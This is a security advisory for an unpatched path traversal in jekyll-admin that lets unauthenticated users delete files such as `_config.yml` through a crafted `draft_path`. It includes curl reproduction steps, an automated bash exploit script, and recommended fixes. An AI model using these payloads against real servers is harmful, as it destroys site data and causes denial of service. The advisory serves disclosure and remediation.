# Security Advisory: Arbitrary File Deletion via Draft Path Traversal in jekyll-admin

> **Identifier:** JM-36 / Pending CVE assignment
> **Publication Date:** 15/11/2026
> **Last Updated:** 15/11/2026
> **Severity:** High
> **CVSS:** 8.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`
> **CWE:** CWE-22: Improper Limitation of a Pathname (Path Traversal), CWE-862: Missing Authorization
> **Status:** Unpatched (confirmed in 0.1.1 and 0.12.0)

---

## 1. Executive Summary

The `PUT /_api/collections/:collection/documents/:path` endpoint in jekyll-admin accepts an attacker-controlled `draft_path` field and uses it to delete a file from the site source directory when `published: true`. The path is passed through `Jekyll.sanitized_path` which prevents traversal *outside* the site source root, but does not prevent deletion of arbitrary files *within* the source. An unauthenticated attacker can delete `_config.yml`, data files, posts, layouts, or any other file in the site source, causing site corruption or persistent denial of service. Confirmed live in jekyll-admin 0.1.1 and 0.12.0.

---

## 2. Affected Products

| Product / Component | Affected Versions | Fixed Version | Status |
|---|---|---|---|
| jekyll-admin (gem) | 0.1.1, 0.12.0 (latest) | None | Affected |
| `lib/jekyll-admin/server/collection.rb` | All | None | Affected |

- **Repository:** https://github.com/jekyll/jekyll-admin
- **Ecosystem:** RubyGems
- **Evaluated stacks:** Ruby 2.7.8 / Sinatra 1.4.8 (0.1.1) and Ruby 3.2 / Sinatra 4.2.1 (0.12.0)

---

## 3. Vulnerability Description

When a draft is published (moved to `_posts/`), the server deletes the original draft file. The path of the draft to delete is taken directly from the request payload `draft_path` field:

**Root cause — `lib/jekyll-admin/server/collection.rb`:**

```ruby
def draft_path
  sanitized_path File.join("_drafts", request_payload["draft_path"])
end

# In the PUT handler:
def write_document
  # ...
  delete_file(draft_path) if request_payload["published"]
  # ...
end
```

`sanitized_path` is defined as:

```ruby
def sanitized_path(path)
  Jekyll.sanitized_path(site.source, path)
end
```

`Jekyll.sanitized_path` only blocks paths that escape the site source root (e.g., `../../etc/passwd`). It does NOT block paths that traverse *within* the source, such as `../_config.yml` (which resolves to `site_source/_config.yml`). The attacker controls `draft_path` and can target any file within the site source.

**Attack vector:**

```
draft_path = "../_config.yml"
→ File.join("_drafts", "../_config.yml") = "_drafts/../_config.yml"
→ sanitized_path resolves to: /site/_config.yml
→ delete_file deletes /site/_config.yml
```

The endpoint returns HTTP 500 after the deletion (a `NoMethodError` on `written_file.to_api` for nil), but the file is already deleted at that point. The error occurs because the write operation also fails, but `delete_file` is called before `write_file`.

---

## 4. Proof of Concept

### Manual reproduction

```bash
TARGET="http://127.0.0.1:4000"

# Create a victim file to demonstrate arbitrary deletion
curl -X PUT "$TARGET/_api/data/victim.yml" \
  -H "Content-Type: application/json" \
  -d '{"raw_content":"sensitive: data"}'

# Verify it exists
curl -s "$TARGET/_api/data/victim.yml" | python3 -m json.tool

# Delete via draft_path traversal
curl -X PUT "$TARGET/_api/collections/posts/documents/poc.md" \
  -H "Content-Type: application/json" \
  -d '{
    "front_matter": {"title": "poc", "date": "2024-01-01"},
    "raw_content": "poc",
    "published": true,
    "draft_path": "../../_data/victim.yml"
  }'
# Returns HTTP 500 — but the file is deleted

# Verify deletion
curl -s -o /dev/null -w "%{http_code}" "$TARGET/_api/data/victim.yml"
# Returns 404 — file deleted
```

### Automated PoC

```bash
#!/usr/bin/env bash
# JM-36: Arbitrary File Deletion via Draft Path Traversal
# Target: jekyll-admin (all versions including 0.12.0)
# CWE-22 + CWE-862: Path Traversal + Missing Authorization
# Impact: Unauthenticated deletion of any file within site source
# Author: Authorized security research lab
# Usage: ./poc.sh [TARGET_URL] [FILE_TO_DELETE]

set -euo pipefail

TARGET="${1:-http://127.0.0.1:4000}"
# Default victim: _config.yml (crashes the site on next restart)
VICTIM="${2:-../_config.yml}"

echo "[*] JM-36: Arbitrary File Deletion via Draft Path Traversal"
echo "[*] Target: $TARGET"
echo "[*] File to delete (relative to _drafts/): $VICTIM"
echo ""

# Step 1: Create a valid post to publish (triggers draft deletion logic)
# The 'draft_path' field is used to delete the source draft when 'published: true'
# It is passed through sanitized_path but NOT validated for path traversal
# within the site source directory.

POST_PATH="2024-01-01-deletion-poc.md"

echo "[*] Step 1: Sending PUT to collections/posts/documents with malicious draft_path..."

RESPONSE=$(curl -s -w "\nHTTP_CODE:%{http_code}" \
  -X PUT "$TARGET/_api/collections/posts/documents/$POST_PATH" \
  -H "Content-Type: application/json" \
  -d "{
    \"front_matter\": {\"title\": \"poc\", \"date\": \"2024-01-01\"},
    \"raw_content\": \"deletion poc\",
    \"published\": true,
    \"draft_path\": \"$VICTIM\"
  }")

HTTP_CODE=$(echo "$RESPONSE" | grep "HTTP_CODE:" | cut -d: -f2)
BODY=$(echo "$RESPONSE" | grep -v "HTTP_CODE:")

echo "[+] HTTP Response: $HTTP_CODE"

# Note: 500 response may still indicate successful deletion
# (error occurs AFTER delete_file is called, during written_file.to_api)
if echo "$BODY" | grep -q "NoMethodError\|to_api.*nil\|500"; then
  echo "[!] Server returned 500 — checking if deletion occurred despite error..."
fi

echo ""
echo "[*] Step 2: Verifying deletion via GET..."
CHECK=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/_api/configuration")

if [ "$CHECK" -eq 500 ] || [ "$CHECK" -eq 404 ]; then
  echo "[CONFIRMED] _config.yml deleted — server config endpoint now returns $CHECK"
elif [ "$CHECK" -eq 200 ]; then
  echo "[INFO] Target file may still exist (HTTP $CHECK) — check manually"
  echo "[INFO] Try a file that exists in _drafts/ path: ./poc.sh $TARGET '../_data/somefile.yml'"
fi

echo ""
echo "[*] Cleanup: removing test post if created"
curl -s -o /dev/null -X DELETE "$TARGET/_api/collections/posts/documents/$POST_PATH" || true
```

---

## 5. Impact

An unauthenticated remote attacker can delete any file within the Jekyll site source directory:

- **`_config.yml`**: Site becomes non-functional on next Jekyll restart (immediate DoS)
- **`_layouts/default.html`**: All pages render broken
- **`_data/*.yml`**: Data files destroyed, potentially causing application errors
- **`_posts/*.md`**: Content destroyed (data loss)
- **`Gemfile` / `Gemfile.lock`**: Breaks future bundle installs

This is a **destructive, irreversible** action — deleted files cannot be recovered unless backups exist.

---

## 6. Root Cause Analysis

The vulnerability stems from an incomplete trust boundary:

1. `Jekyll.sanitized_path` was designed to prevent **out-of-source** traversal (e.g., `../../etc/passwd`). It was never intended to prevent **intra-source** traversal.
2. The `draft_path` field is intended to only receive filenames within `_drafts/`, but no validation enforces this constraint.
3. The lack of authentication (JM-28) means any network attacker can reach this endpoint.

**Fix recommendation:**

```ruby
def draft_path
  # Validate that draft_path does not contain path separators
  raw = request_payload["draft_path"].to_s
  raise Sinatra::BadRequest, "Invalid draft_path" if raw.include?("/") || raw.include?("\\")
  sanitized_path File.join("_drafts", raw)
end
```

A more robust fix validates that the resolved path is a child of `_drafts/`:

```ruby
def draft_path
  base = File.expand_path(sanitized_path("_drafts"))
  full = File.expand_path(sanitized_path(File.join("_drafts", request_payload["draft_path"].to_s)))
  raise Sinatra::BadRequest unless full.start_with?(base + "/")
  full
end
```

---

## 7. Timeline

| Date | Event |
|---|---|
| 2026-11-15 | Vulnerability discovered in lab environment |
| 2026-11-15 | Confirmed in jekyll-admin 0.1.1 and 0.12.0 |
| 2026-11-15 | Report prepared |
| 2027-01-27 | 90-day coordinated disclosure deadline |

---

## 8. References

- CWE-22: https://cwe.mitre.org/data/definitions/22.html
- CWE-862: https://cwe.mitre.org/data/definitions/862.html
- `Jekyll.sanitized_path` source: https://github.com/jekyll/jekyll/blob/master/lib/jekyll/utils.rb
- Previous disclosure email: `report/email_disclosure_mertkahyaoglu.md`
- Related finding: JM-28 (Missing Authorization enables unauthenticated access to this endpoint)

---

*This advisory was prepared as part of authorized security research. The researcher has no affiliation with the jekyll-admin project.*
